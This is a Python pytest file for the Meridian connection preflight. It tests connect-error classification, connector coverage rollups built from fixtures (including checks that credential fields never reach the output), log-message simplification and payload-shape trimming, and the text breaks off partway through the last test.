#!/usr/bin/env python3
"""
Automated smoke test for the Meridian connection preflight (SKILL.md section 1).

Covers the *deterministic* parts of onboarding — the bits that don't need a live stack:

  1. Error classification  : HTTP status / network error -> connect `state`
                             (401->auth_error, 403->forbidden, other HTTP->http_error, none->unreachable)
  2. not_configured (E2E)  : with no MERIDIAN_* env vars and an empty HOME, `meridian.py connect`
                             must return state=not_configured and list both missing fields,
                             making NO network call.
  3. connector rollup      : the SKILL.md section 1.5 data-coverage aggregation, driven off a fixture
                             instead of a live stack - health verdicts, the service-name fallback
                             when a run is filed under another profile, failure grouping, and the
                             promise that no credential field survives extraction.
  4. profile insights      : the governance recommendation reads the tool's name out of the findings
                             instead of naming one vendor, and degrades to a generic phrase when the
                             data doesn't say - so a report never points at the wrong console.
  5. profile shape         : an investigation answer arrives complete in one call - `findings` and
                             `recommendations` in the JSON (they used to exist only inside the
                             rendered PDF, so asking "what should we do" cost ~4s of headless
                             Chrome), and a human-looking name resolves in one round trip.

These map to evals 14 (not_configured) and the state logic behind 15/16/http_error in evals.json.
Runs fully offline; safe for CI.

Optional live check (needs a reachable stack + valid config or MERIDIAN_* env):
    uv run --project scripts/tools pytest evals --live
It asserts a real `connect` returns state=connected with numeric asset/user counts, never leaks more
than the last 4 chars of the token, and that `connectors` returns a coherent coverage summary with no
credential fields in it.

Usage:
    uv run --project scripts/tools pytest evals             # offline deterministic tests
    uv run --project scripts/tools pytest evals --live      # also hit the configured stack
"""
import argparse
import datetime
import hashlib
import importlib.util
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import time

import pytest
import pytest_check

HERE = os.path.dirname(os.path.abspath(__file__))
MERIDIAN_PY = os.path.join(os.path.dirname(HERE), "scripts", "meridian.py")


def check(name, got, want):
    pytest_check.equal(got, want, name)


def load_meridian():
    spec = importlib.util.spec_from_file_location("meridian", MERIDIAN_PY)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    # Fixtures write tokens and assert on them, so writes stay plaintext unless a test opts in
    # (test_token_*). Decryption stays on: --live reads the operator's real, protected config.
    mod._PROTECT_WRITES = False
    return mod


@pytest.fixture(scope="session")
def m():
    return load_meridian()


def test_classify(m):
    cases = [
        ("HTTP 401: {\"code\":401001}",                          ("auth_error", 401)),
        ("HTTP 403: Forbidden",                                  ("forbidden", 403)),
        ("HTTP 500: Internal Server Error",                      ("http_error", 500)),
        ("HTTP 404: Not Found",                                  ("http_error", 404)),
        ("<urlopen error [Errno 11001] getaddrinfo failed>",     ("unreachable", None)),
        ("<urlopen error [Errno -2] Name or service not known>", ("unreachable", None)),
        ("",                                                     ("unreachable", None)),
        # A trust failure has no HTTP status and used to fall through to `unreachable`.
        (m.TLS_VERIFY_FAILED + " for x.example: unable to get local issuer certificate. If ... HTTP 403",
                                                                 ("tls_untrusted", None)),
        (m.TLS_BUNDLE_PROBLEM + ": /x.pem (MERIDIAN_CA_BUNDLE / ca_bundle) can't be read",
                                                                 ("tls_untrusted", None)),
    ]
    for err, want in cases:
        check("classify(%r)" % (err[:32] + ("..." if len(err) > 32 else "")),
              m.classify_connect_error(err), want)


@pytest.mark.skipif(sys.version_info < (3, 10), reason="sys.stdlib_module_names is 3.10+")
def test_skill_is_stdlib_only():
    """The suite runs with test dependencies installed, so only this catches a third-party import."""
    import ast
    with open(MERIDIAN_PY, encoding="utf-8") as f:
        tree = ast.parse(f.read())
    imported = {alias.name for node in ast.walk(tree) if isinstance(node, ast.Import)
                for alias in node.names}
    imported |= {node.module for node in ast.walk(tree)
                 if isinstance(node, ast.ImportFrom) and node.level == 0 and node.module}
    third_party = sorted(name for name in imported if name.split(".")[0] not in sys.stdlib_module_names)
    check("meridian.py imports only the standard library", third_party, [])


def test_lazy_imports(monkeypatch):
    """Four stdlib modules are deferred to their call sites; assert they stay deferred.

    One process runs per verb, so import cost is paid on every single invocation. Measured with
    `python -X importtime` on this file: concurrent.futures 25.4ms, hashlib 16.0ms, difflib 8.0ms,
    secrets 4.0ms -- ~53ms of module import, for modules most verbs never touch. End to end that is
    31ms off the total import time (118.9 -> 87.8) and 25-40ms off every verb's wall clock.

    This is guarded because the regression is invisible: adding `import hashlib` to the top of the
    file breaks nothing, passes every other test, and silently gives the time back. Checked in a
    subprocess -- by the time the suite runs in-process, its own imports have polluted sys.modules.

    Deliberately NOT deferred, so don't "finish the job": `http.client`/`ssl`/`socket`, because
    `_TRANSPORT_ERRS` is a module-level tuple built from `http.client.HTTPException` and deferring it
    means restructuring the one HTTP chokepoint; and `csv`/`datetime`, whose 0.9ms combined is below
    noise. `shutil` cannot be deferred at all -- argparse imports it itself for the terminal width.
    """
    DEFERRED = ("concurrent.futures", "hashlib", "difflib", "secrets")
    probe = (
        "import importlib.util, sys\n"
        "spec = importlib.util.spec_from_file_location('m', %r)\n"
        "m = importlib.util.module_from_spec(spec)\n"
        "spec.loader.exec_module(m)\n"
        "print(','.join(n for n in %r if n in sys.modules))\n" % (MERIDIAN_PY, DEFERRED)
    )
    proc = subprocess.run([sys.executable, "-c", probe], capture_output=True, text=True, timeout=60)
    check("the probe ran", proc.returncode, 0)
    eager = [x for x in proc.stdout.strip().split(",") if x]
    check("no deferred module is imported at module level", eager, [])

    # ...and each is genuinely reachable where it is needed, or the deferral broke a code path.
    # A NameError from a missed call-site import would only fire on these paths, which is exactly
    # the shape of bug a "modules aren't imported" check alone would bless.
    m = load_meridian()
    check("hashlib reachable: cache key", isinstance(m._rescache_key("k", a=1), str), True)
    check("hashlib reachable: entity hashing", len(m.hash_entity("salt", "name")), 16)
    check("hashlib reachable: salt id", len(m.salt_id("salt")), 8)
    check("concurrent.futures reachable: parallel()", m.parallel([lambda: 1, lambda: 2]), [1, 2])

    monkeypatch.setattr(m, "_FIELD_MAP", dict(m._FIELD_MAP))
    m._FIELD_MAP["asset"] = {"Asset_Type": "String", "Asset_Name": "String"}
    # field_problem() is the difflib caller: it must still produce the did-you-mean.
    msg = m.field_problem("asset", "Asset_Typo")
    check("difflib reachable: did-you-mean is produced", "Did you mean" in (msg or ""), True)
    check("...naming the near match", "Asset_Type" in (msg or ""), True)


def test_not_configured():
    with tempfile.TemporaryDirectory() as tmp:
        env = {k: v for k, v in os.environ.items() if not k.startswith("MERIDIAN_")}
        # Point HOME/USERPROFILE at an empty dir so no config.json is found on any OS.
        env["HOME"] = tmp
        env["USERPROFILE"] = tmp
        env.pop("HOMEDRIVE", None)
        env.pop("HOMEPATH", None)
        proc = subprocess.run([sys.executable, MERIDIAN_PY, "connect"],
                              capture_output=True, text=True, env=env, timeout=30)
        try:
            out = json.loads(proc.stdout)
        except (ValueError, json.JSONDecodeError):
            check("connect returns JSON", False, True)
            print("          stdout: %r\n          stderr: %r" % (proc.stdout, proc.stderr))
            return
        check("state == not_configured", out.get("state"), "not_configured")
        check("missing == [fqdn, api_token]", sorted(out.get("missing", [])), ["api_token", "fqdn"])
        check("no counts reported", "assetCount" in out, False)


# A stack in miniature, shaped like the real payloads: two AWS-ish services that pass, an Intune
# profile whose services fail with one identical message, a Datadog profile whose run only warned, a
# cert profile that has never run, and a disabled AD profile whose data is still in the stack. The
# credential fields (host / password / field_metadata) are here on purpose - extraction must drop them.
# So are the fields NOBODY HAS SEEN YET. Platform security is migrating connector secrets to Vault,
# and from 2026-10-05 this endpoint returns a vault path in place of the encrypted string. The
# protection is an allow-list -- summarize_connectors builds a new dict from named keys -- so an
# unanticipated field is dropped by construction rather than by matching a pattern. Pinning that
# PROPERTY matters more than pinning the field names that happen to exist today: without it the
# suite would keep describing the pre-Vault world and still pass, and a later loosening of the
# extraction to a deny-list would go unnoticed exactly when the response shape was changing.
FIXTURE_PROFILES = {"connectorProfiles": [
    {"display_name": "Amazon Web Services (AWS)", "bridge_name": "aws", "profile_name": "Prod",
     "group": "Cloud Infrastructure", "host": "10.0.0.9", "password": "gAAAAABsecret",
     "field_metadata": {"password": "encrypt;required"},
     "vault_path": "secret/data/meridian/aws/prod",
     "secret_ref": "kv/meridian/aws#password",
     "proxy": {"host": "proxy.internal.invalid", "port": 8080},
     "config": {"role_arn": "role-placeholder-value", "region": "us-east-1"},
     "services_list": [
         {"service": "aws_ec2", "display_name": "AWS EC2", "status": "OK", "activity": True},
         {"service": "aws_s3", "display_name": "AWS S3", "status": "OK", "activity": True}]},
    {"display_name": "Microsoft Intune", "bridge_name": "intune", "profile_name": "Default profile",
     "group": "Asset Management",
     "services_list": [
         {"service": "intune_device", "display_name": "Intune Device", "status": "FAIL",
          "activity": True, "message": "401 Client Error: Unauthorized"},
         {"service": "intune_user", "display_name": "Intune User", "status": "FAIL",
          "activity": True, "message": "401 Client Error: Unauthorized"}]},
    {"display_name": "Datadog Enterprise", "bridge_name": "datadog", "profile_name": "Lucidum",
     "group": "Monitoring",
     "services_list": [
         {"service": "datadog_host", "display_name": "Datadog Host", "status": "OK", "activity": True},
         {"service": "datadog_user", "display_name": "Datadog User", "status": "OK", "activity": False}]},
    {"display_name": "Domain Certificate", "bridge_name": "cert_info", "profile_name": "Default profile",
     "group": "Certificates",
     "services_list": [{"service": "cert_info", "display_name": "Cert Info", "status": "OK", "activity": True}]},
    {"display_name": "Microsoft Active Directory (AD)", "bridge_name": "ad_ldap", "profile_name": "Lucidum",
     "group": "Identity Access Management", "username": "LDAP\\svc",
     "services_list": [{"service": "ad_user", "display_name": "AD User", "status": "FAIL", "activity": False}]},
]}

FIXTURE_RUNS = {"content": [
    # aws_ec2 ran under 'Default profile' while the configured profile is 'Prod' -> service fallback
    {"bridge_name": "aws_ec2", "platform": "aws", "profile": "Default profile", "status": "Success",
     "output_records": 6100, "_utc": "2026-07-27T14:00:00.000+00:00", "_time": 1785164000},
    {"bridge_name": "aws_s3", "platform": "aws", "profile": "Prod", "status": "Success",
     "output_records": 700, "_utc": "2026-07-27T14:01:00.000+00:00", "_time": 1785164060},
    # an older run for the same key must lose to the newer one above
    {"bridge_name": "aws_s3", "platform": "aws", "profile": "Prod", "status": "FAILED",
     "output_records": 1, "_utc": "2026-07-20T14:01:00.000+00:00", "_time": 1784500000},
    {"bridge_name": "datadog_host", "platform": "api", "profile": "Lucidum", "status": "Warning",
     "output_records": 600, "_utc": "2026-07-27T14:02:00.000+00:00", "_time": 1785164120},
    # ingesting with its profile switched off - real records, nothing refreshing them
    {"bridge_name": "ad_user", "platform": "api", "profile": "Default profile", "status": "Success",
     "output_records": 6230, "_utc": "2026-07-27T14:03:00.000+00:00", "_time": 1785164180},
    # no profile configured for this one at all
    {"bridge_name": "okta_user", "platform": "api", "profile": "Default profile", "status": "Error",
     "output_records": 5607, "_utc": "2026-07-27T14:04:00.000+00:00", "_time": 1785164240,
     "event_messages": "Okta | rate limited"},
    # neither of these brings data in: outbound action, and the internal merger
    {"bridge_name": "webhook", "platform": "action", "profile": "Recertification", "status": "SUCCESS",
     "output_records": 353, "_utc": "2026-07-27T15:00:00.000+00:00", "_time": 1785166000},
    {"bridge_name": "Lucidum Asset Merger", "platform": "ML-ENGINE", "profile": None, "status": "Warning",
     "output_records": 34201, "_utc": "2026-07-27T15:01:00.000+00:00", "_time": 1785166060},
]}


def test_connector_rollup(m, monkeypatch):
    calls = []

    def fake_call(method, endpoint, body=None, retries=1):
        calls.append(endpoint)
        if "connector/profile" in endpoint:
            return FIXTURE_PROFILES
        if "metrics/connector" in endpoint:
            return FIXTURE_RUNS
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    out = m.summarize_connectors()
    brief_calls = len(calls)
    # The --full shape as well, because the leak assertions below are worthless without it.
    # `brief` (the default) reshapes rows through _brief_connectors, which rebuilds them from
    # named keys -- so a field leaking out of summarize_connectors itself is invisible in the
    # brief output while sitting in plain view of anyone running `connectors --full`. Proven,
    # not assumed: adding a passthrough key to the profile extraction left every one of these
    # checks passing until this second call existed.
    full = m.summarize_connectors(brief=False)

    check("both endpoints read, once each", brief_calls, 2)
    check("whole run history in one call", any("size=2000" in c for c in calls), True)
    check("profiles fetched", out["fetched"]["profiles"], "ok")
    check("ingestion fetched", out["fetched"]["ingestion"], "ok")

    s = out["summary"]
    # AD's only service is disabled, so its profile is not an enabled connector.
    check("enabled connectors (disabled profile excluded)", s["connectorsEnabled"], 4)
    check("enabled services (disabled service excluded)", s["servicesEnabled"], 6)
    check("services passing", s["servicesPassing"], 4)
    check("services failing", s["servicesFailing"], 2)
    check("health tally ok/degraded/failing/idle",
          [s["healthy"], s["degraded"], s["failing"], s["idle"]], [1, 1, 1, 1])
    # 6100 + 700 + 600 + 6230 + 5607; the action and merger rows are counted, not ingested.
    check("recordsLastRun counts each run once", s["recordsLastRun"], 19237)
    check("ingesting sources", s["ingestingSources"], 5)
    check("outbound actions counted separately", s["outboundActions"], 1)
    check("pipeline runs counted separately", s["pipelineRuns"], 1)
    check("last ingest is the newest run", s["lastIngestUtc"], "2026-07-27T14:04:00.000+00:00")

    rows = {(c["connector"], c["profile"]): c for c in out["connectors"]}
    aws = rows[("Amazon Web Services (AWS)", "Prod")]
    check("AWS healthy", aws["health"], "ok")
    check("AWS records (newest run per service)", aws["lastIngest"]["records"], 6800)
    check("AWS run matched by service name only", aws.get("ingestProfileInferred"), True)
    intune = rows[("Microsoft Intune", "Default profile")]
    check("Intune failing", intune["health"], "failing")
    check("Intune has no ingest block", "lastIngest" in intune, False)
    dd = rows[("Datadog Enterprise", "Lucidum")]
    check("Datadog degraded by a warning run", dd["health"], "degraded")
    check("Datadog counts only its enabled service", dd["servicesEnabled"], 1)
    cert = rows[("Domain Certificate", "Default profile")]
    check("cert connector is idle (green, never ran)", cert["health"], "idle")
    check("worst connector sorts first", out["connectors"][0]["health"], "failing")

    fails = out["failures"]
    check("one grouped failure per distinct message", len(fails), 2)
    check("grouped failure lists both services", sorted(fails[0]["services"]), ["Intune Device", "Intune User"])
    check("grouped failure counts services", fails[0]["serviceCount"], 2)
    check("connection-test failures rank first", fails[0]["kind"], "connection-test")
    check("failed ingestion reported too", fails[1]["kind"], "ingestion")
    check("nothing truncated at defaults", [out["failuresTruncated"], out["otherSourcesTruncated"]], [0, 0])

    other = {o["source"]: o for o in out["otherSources"]}
    check("disabled-profile source still listed", other["Microsoft Active Directory (AD)"]["records"], 6230)
    check("...and flagged as configured", other["Microsoft Active Directory (AD)"]["configured"], True)
    check("unconfigured source gets a readable name", "Okta User" in other, True)
    check("...and flagged as unconfigured", other["Okta User"]["configured"], False)
    check("Okta run health from its Error status", other["Okta User"]["health"], "fail")
    check("connector-covered services aren't repeated here",
          [k for k in other if k.startswith("Amazon") or k.startswith("Datadog")], [])

    # Extraction must keep every credential-ish field out of the summary.
    blob = json.dumps(out) + json.dumps(full)
    for leak in ("password", "gAAAAAB", "field_metadata", "10.0.0.9", "LDAP", "username"):
        check("no %r in output" % leak, leak in blob, False)
    # The post-Vault shape, and the non-secret configuration that a secret migration does not
    # remove. None of these are named by the allow-list, so none may appear whatever they are
    # called upstream.
    for future in ("vault_path", "secret/data", "secret_ref", "kv/meridian",
                   "proxy.internal.invalid", "role_arn", "role-placeholder-value"):
        check("no %r in output" % future, future in blob, False)

    check("pretty name: acronym + word", m._pretty_name("sepm_computers"), "SEPM Computers")
    check("pretty name: short non-acronym word", m._pretty_name("pan_vpn_log"), "PAN VPN Log")
    check("pretty name: 4-letter acronym", m._pretty_name("infoblox_dhcp"), "Infoblox DHCP")
    check("pretty name: ordinary words", m._pretty_name("okta_user"), "Okta User")
    check("profile object reduced to its name",
          m._profile_name({"profile_name": "Lucidum OCI", "config": {"password": "x"}}), "Lucidum OCI")
    check("run status casing/compound handling",
          [m._run_health(x) for x in ("Success", "SUCCESS", "Warning", "Warning&Error", "Error", "FAILED", None)],
          ["ok", "ok", "warn", "fail", "fail", "fail", "unknown"])

    # A scoped token that can read one endpoint but not the other must degrade, never raise - and an
    # unreadable run history must not be reported as "nothing has ingested".
    def half_blocked(method, endpoint, body=None, retries=1):
        if "connector/profile" in endpoint:
            return FIXTURE_PROFILES
        raise RuntimeError('HTTP 403: {"code":403001,"message":"Forbidden"}')

    monkeypatch.setattr(m, "call", half_blocked)
    part = m.summarize_connectors()
    check("blocked half reported, not raised", part["fetched"]["profiles"], "ok")
    check("...with the error on the other half", "403" in part["fetched"]["ingestion"], True)
    check("connectors still enumerated", part["summary"]["connectorsEnabled"], 4)
    check("no connector called idle without run data", part["summary"]["idle"], 0)
    check("connection tests still judged", part["summary"]["failing"], 1)

    monkeypatch.setattr(m, "call", lambda *a, **k: (_ for _ in ()).throw(RuntimeError("HTTP 403: Forbidden")))
    none = m.summarize_connectors()
    check("both halves blocked still returns a summary", none["summary"]["connectorsEnabled"], 0)
    check("...and says why for each half",
          ["403" in none["fetched"]["profiles"], "403" in none["fetched"]["ingestion"]], [True, True])


def test_connector_warning_messages(m):
    """A `degraded` connector used to say THAT its last run wasn't clean but never WHY - the per-
    service `event_messages` were read, mangled through _short() into a raw loguru dump, and then
    discarded entirely once several services rolled up into one connector verdict. `connectors[].
    lastIngest.notes` now carries the actual cause, in the reader's terms rather than a log line."""
    loguru_list = [{"WARNING": "2026-08-26 04:29:19.400 | WARNING  | loguru._logger:warning:1979 - "
                                "no local data template and save options, or invalid json file format\n"},
                   {"WARNING": "2026-08-26 04:29:19.401 | WARNING  | loguru._logger:warning:1979 - "
                                "no local data template and save options, or invalid json file format\n"}]
    check("loguru framing stripped, identical repeats deduped to one", m._friendly_event_message(loguru_list),
          "no local data template and save options, or invalid json file format")

    distinct = [{"WARNING": "2026-08-26 04:22:00.000 | WARNING | m:f:1 - first distinct problem\n"},
                {"WARNING": "2026-08-26 04:22:01.000 | WARNING | m:f:2 - second distinct problem\n"},
                {"WARNING": "2026-08-26 04:22:02.000 | WARNING | m:f:3 - third distinct problem\n"}]
    check("capped to `limit` distinct messages, joined",
          m._friendly_event_message(distinct, limit=2),
          "first distinct problem; second distinct problem")

    # A collapsed traceback truncated from the front is all frames and no cause. Measured on a live
    # stack, a whole group of connectors shared this exact message and every visible character of it was botocore
    # frame noise; the AccessDeniedException naming an actual AWS permission gap fell off the end.
    tb = ("2026-08-19 04:21:59.880 | WARNING | loguru._logger:warning:1896 - Traceback (most recent "
          'call last): File "aws_org.py", line 73, in tmp.app.data.aws_org.get_account File '
          '"/usr/local/lib/python3.10/site-packages/botocore/paginate.py", line 272, in __iter__ '
          "response = self._make_request(current_kwargs) File "
          '"/usr/local/lib/python3.10/site-packages/botocore/client.py", line 1078, in _make_api_call '
          "raise error_class(parsed_response, operation_name) "
          "botocore.errorfactory.AccessDeniedException: An error occurred (AccessDeniedException) "
          "when calling the ListAccounts operation: You don't have permissions to access this resource.")
    check("a traceback reduces to the exception it raised, not its call frames",
          m._friendly_event_message([{"WARNING": tb}]),
          "botocore.errorfactory.AccessDeniedException: An error occurred (AccessDeniedException) when "
          "calling the ListAccounts operation: You don't have permissions to access this resource.")
    check("...so it survives the 200-char cap intact",
          "permissions to access this resource" in m._friendly_event_message([{"WARNING": tb}]), True)
    check("the last exception wins, not a summary prefix",
          m._friendly_event_message([{"WARNING": "run-adhoc error: KeyError:'x' Traceback (most "
                                                 'recent call last): File "a.py", line 1, in f '
                                                 "IndexError: list index out of range"}]),
          "IndexError: list index out of range")
    check("two paths failing the same way collapse to one message",
          m._friendly_event_message([{"WARNING": 'Traceback (most recent call last): File "a.py", '
                                                 "line 1, in f ValueError: bad input"},
                                     {"WARNING": 'Traceback (most recent call last): File "b.py", '
                                                 "line 9, in g ValueError: bad input"}]),
          "ValueError: bad input")
    check("a traceback with no recognisable exception keeps its tail, not its frames",
          m._traceback_cause('Traceback (most recent call last): File "a.py", line 1, in f '
                             "something odd happened downstream"),
          "Traceback (most recent call last): something odd happened downstream")
    check("a message with no traceback is untouched",
          m._traceback_cause("MAC_Address does not exist in dataframe"),
          "MAC_Address does not exist in dataframe")

    check("plain string (no loguru framing) passes through unchanged",
          m._friendly_event_message("Okta | rate limited"), "Okta | rate limited")
    check("empty list -> None", m._friendly_event_message([]), None)
    check("None -> None", m._friendly_event_message(None), None)

    def run(service, status, msg, t):
        return {"service": service, "status": status, "records": 1, "utc": "2026-08-26T00:00:00Z",
                "_time": t, "message": msg}

    clean = m._last_ingest([run("svc_a", "Success", None, 1), run("svc_b", "Success", None, 2)])
    check("no notes when every service is clean", "notes" in clean, False)

    warned = m._last_ingest([run("svc_a", "Success", None, 1),
                              run("svc_b", "Warning", "quota nearly exhausted", 2)])
    check("a warn-tier run gets a note", len(warned.get("notes", [])), 1)
    check("...naming the message", warned["notes"][0]["message"], "quota nearly exhausted")
    check("...and the service", warned["notes"][0]["services"], ["svc_b"])
    check("...tagged as a warning, not a failure", warned["notes"][0]["severity"], "warn")

    shared = m._last_ingest([run("svc_a", "Warning", "same problem", 1),
                              run("svc_b", "Warning", "same problem", 2),
                              run("svc_c", "Warning", "different problem", 3)])
    check("identical messages across services collapse into one note", len(shared["notes"]), 2)
    check("...listing both affected services", sorted(shared["notes"][0]["services"]), ["svc_a", "svc_b"])
    check("...biggest group first", shared["notes"][0]["message"], "same problem")

    mixed = m._last_ingest([run("svc_a", "Warning", "just a warning", 1),
                             run("svc_b", "Error", "an actual failure", 2)])
    check("fail-tier note ranks ahead of a warn-tier one", mixed["notes"][0]["severity"], "fail")
    check("...even though it's the smaller group", mixed["notes"][0]["message"], "an actual failure")
    check("overall verdict is the worse of the two", mixed["health"], "fail")


def test_connector_brief_shape(m, monkeypatch):
    """`connectors` is the one call SKILL.md makes mandatory every session, so its payload is pure
    overhead on whatever the user actually asked. Measured on a live stack it was 75,288
    chars (~20,900 tokens), two thirds of it the connector block -- while most connectors
    were ingesting *and* warning, drawing twice as many note instances as distinct messages. One
    message appeared on a large group of connectors; about half the message chars were byte-identical
    repeats.

    Brief mode reshapes that message-first. What this guards is the set of things it must NOT cost:

      * no connector row may be dropped -- `_snapshot_coverage` asserts len(failingNames) == failing,
        so a missing row makes a trend report movement in coverage that never happened;
      * a row that warned must stay marked as having warned even when its cause loses the cap, or a
        truncated detail reads as a clean run (§1.5 depends on a blank warning cell meaning clean);
      * both §1.5 tables have to stay populated -- failing rows must not spend the delivering-row
        detail budget, which is exactly the bug the first draft shipped with;
      * `--full` has to still produce the per-row notes[] the shape replaced.
    """

    # 24 connectors: 2 fail their connection test, 20 ingest fine but share only 3 distinct warnings
    # (so the message table dedupes hard), and 2 are clean. Enough to trip both caps.
    profiles, runs = [], []
    for i in range(24):
        fails = i < 2
        profiles.append({"display_name": "Conn%02d" % i, "bridge_name": "b%02d" % i,
                         "profile_name": "P%02d" % i, "group": "Group%d" % (i % 3),
                         "services_list": [{"service": "s%02d" % i, "display_name": "S%02d" % i,
                                            "status": "FAIL" if fails else "OK", "activity": True,
                                            "message": "401 Unauthorized" if fails else None}]})
        if fails:
            continue
        clean = i >= 22
        runs.append({"bridge_name": "s%02d" % i, "platform": "api", "profile": "P%02d" % i,
                     "status": "Success" if clean else "Warning",
                     # Descending records, so the detail window is a known prefix.
                     "output_records": 10000 - i * 100,
                     "_utc": "2026-08-26T00:00:00.000+00:00", "_time": 1790000000 + i,
                     "event_messages": None if clean else "shared cause %d" % (i % 3)})

    def fake_call(method, endpoint, body=None, retries=1):
        if "connector/profile" in endpoint:
            return {"connectorProfiles": profiles}
        if "metrics/connector" in endpoint:
            return {"content": runs}
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    brief = m.summarize_connectors(brief=True)
    full = m.summarize_connectors(brief=False)

    check("brief is labelled as such", brief["shape"], "brief")
    check("full carries no shape marker", "shape" in full, False)

    # --- nothing is dropped -------------------------------------------------------------------
    check("brief keeps every connector row", len(brief["connectors"]), len(full["connectors"]))
    check("...all 24 of them", len(brief["connectors"]), 24)
    check("summary is untouched", brief["summary"], full["summary"])
    check("failures are untouched", brief["failures"], full["failures"])

    # --- the coverage invariant the trend layer rests on --------------------------------------
    cov_b = m._snapshot_coverage(brief, [])
    cov_f = m._snapshot_coverage(full, [])
    check("coverage derived from brief matches coverage from full", cov_b, cov_f)
    check("len(failingNames) == failing still holds",
          len(cov_b["failingNames"]), cov_b["failing"])

    # --- messages are deduped, not repeated ---------------------------------------------------
    groups = brief["warningGroups"]
    check("3 distinct causes across 20 warning connectors", len(groups), 3)
    check("...biggest group first", groups[0]["connectorCount"] >= groups[-1]["connectorCount"], True)
    check("...naming the connectors it affects", len(groups[0]["connectors"]), groups[0]["connectorCount"])
    check("group identity is the qualified one", " (" in groups[0]["connectors"][0], True)
    check("no per-row notes survive in brief",
          any("notes" in (c.get("lastIngest") or {}) for c in brief["connectors"]), False)
    check("--full still carries per-row notes",
          any("notes" in (c.get("lastIngest") or {}) for c in full["connectors"]), True)
    check("brief is materially smaller",
          len(json.dumps(brief)) < len(json.dumps(full)) * 0.8, True)

    # --- a truncated cause must not read as a clean run ---------------------------------------
    # Re-brief a fresh copy of the full result with the caps squeezed down, so the truncation paths
    # run against known inputs rather than whatever the fixture happens to produce at the defaults.
    tight = m._brief_connectors(json.loads(json.dumps(full)), max_warnings=1, max_detail=3)
    check("groups capped to 1", len(tight["warningGroups"]), 1)
    check("...and the drop is counted, not silent", tight["warningGroupsTruncated"], 2)
    check("every warning connector is still marked warned",
          len([c for c in tight["connectors"] if c.get("warned")]), 20)
    # 20 warning connectors over 3 equal-ish causes; the one surviving group's members are detailed,
    # every other warning instance is counted as undetailed. The two must sum to 20.
    check("undetailed instances account for the rest",
          tight["warningsUndetailed"] + tight["warningGroups"][0]["connectorCount"], 20)
    check("a squeezed detail window still yields that many delivering rows",
          len([c for c in tight["connectors"]
               if (c.get("lastIngest") or {}).get("utc")
               and (c["connector"], c["profile"]) not in
               {(f["connector"], f["profile"]) for f in tight["failures"]}]), 3)

    # --- both §1.5 tables stay populated ------------------------------------------------------
    failed_idents = {(f["connector"], f["profile"]) for f in brief["failures"]}
    detailed_delivering = [c for c in brief["connectors"]
                           if (c.get("lastIngest") or {}).get("utc")
                           and (c["connector"], c["profile"]) not in failed_idents]
    check("the delivering table gets its full detail window", len(detailed_delivering), 10)
    check("a failing row never spends that budget",
          all((c["connector"], c["profile"]) not in failed_idents for c in detailed_delivering), True)
    rolled = [c for c in brief["connectors"]
              if (c.get("lastIngest") or {}) and "utc" not in (c.get("lastIngest") or {})]
    check("rolled-up rows keep their record count", all("records" in c["lastIngest"] for c in rolled), True)
    check("...and drop the timestamp/status", all("status" not in c["lastIngest"] for c in rolled), True)
    check("group is dropped from brief rows", any("group" in c for c in brief["connectors"]), False)


def test_preflight_coverage(m, monkeypatch):
    """`_preflight_coverage` -- the rollup `connect --with-connectors` applies on top of brief.

    Brief already cut the payload 71% by inverting it message-first. What it could not cut is the
    row count: SKILL.md §1.5 renders roughly 6-8 delivering rows plus a rollup line and 6-8 needing
    attention, so on a large stack the model is handed every connector's full row to print about a
    third of them. Measured live, nearly two thirds of the block's chars described connectors that
    reach the answer only as "+ N more delivering data: ...".

    This aligns the payload with what §1.5 already prints rather than changing what it prints, so
    the contract needs no edit -- which is the whole design, and what this guards. Every row §1.5
    draws has to arrive unchanged:

      * a row in failures[], or failing outright, is the needs-attention list and is never rolled;
      * a delivering row still carrying lastIngest.status is one of the detail-window rows the
        delivering table draws with its Records and Last-ingest columns, and is never rolled;
      * a rolled row keeps its name, profile and record count, because §1.5 requires the rollup line
        to name connectors and says a bare count is not actionable;
      * a rolled row that warned stays marked warned -- the same rule brief keeps, and the one
        mistake this shape could cause that brief could not: §1.5 reads a blank warning cell as
        "the run was actually clean";
      * summary passes through verbatim, and failures/warningGroups losslessly: each cause is quoted
        once, by `id`, and the rows and failures it covers point at it with `warningIds`. Rebuilding
        the original groups and failure messages from those ids has to give back exactly the input,
        since warningGroups is how §1.5 rule 2 answers "what was the warning". Measured on a live
        stack, the repetition this removes was every connector name, some more than once, plus most
        failure messages, and the block went 18,810 -> 15,693 chars;

    And the invariant one layer down: this is presentation, applied at cmd_connect's boundary only.
    digest/snapshot call summarize_connectors() in-process, so _snapshot_coverage must see exactly
    what it saw before -- asserted here by deriving coverage from the input after the rollup ran,
    which also catches the shape mutating its argument in place.
    """

    # Same population shape as the brief fixture: 2 fail their connection test, 20 ingest with a
    # shared cause, 2 are clean -- enough that the detail window closes and rows actually roll up.
    profiles, runs = [], []
    for i in range(24):
        fails = i < 2
        profiles.append({"display_name": "Conn%02d" % i, "bridge_name": "b%02d" % i,
                         "profile_name": "P%02d" % i, "group": "Group%d" % (i % 3),
                         "services_list": [{"service": "s%02d" % i, "display_name": "S%02d" % i,
                                            "status": "FAIL" if fails else "OK", "activity": True,
                                            "message": "401 Unauthorized" if fails else None}]})
        if fails:
            continue
        clean = i >= 22
        runs.append({"bridge_name": "s%02d" % i, "platform": "api", "profile": "P%02d" % i,
                     "status": "Success" if clean else "Warning",
                     "output_records": 10000 - i * 100,
                     "_utc": "2026-08-26T00:00:00.000+00:00", "_time": 1790000000 + i,
                     "event_messages": None if clean else "shared cause %d" % (i % 3)})

    def fake_call(method, endpoint, body=None, retries=1):
        if "connector/profile" in endpoint:
            return {"connectorProfiles": profiles}
        if "metrics/connector" in endpoint:
            return {"content": runs}
        raise AssertionError("unexpected endpoint %r" % endpoint)

    monkeypatch.setattr(m, "call", fake_call)
    brief = m.summarize_connectors(brief=True)

    baseline = json.loads(json.dumps(brief))          # what cmd_connect --coverage-full would print
    pre = m._preflight_coverage(brief)

    check("preflight is labelled as such", pre["shape"], "preflight")
    check("...and says how many rows moved", pre["deliveringRolledUp"], len(pre["delivering"]))
    check("...in words as well as a key name", "delivering[]" in (pre.get("deliveringNote") or ""), True)
    check("rows did move (the fixture actually exercises it)", pre["deliveringRolledUp"] > 0, True)

    # --- no connector is lost -----------------------------------------------------------------
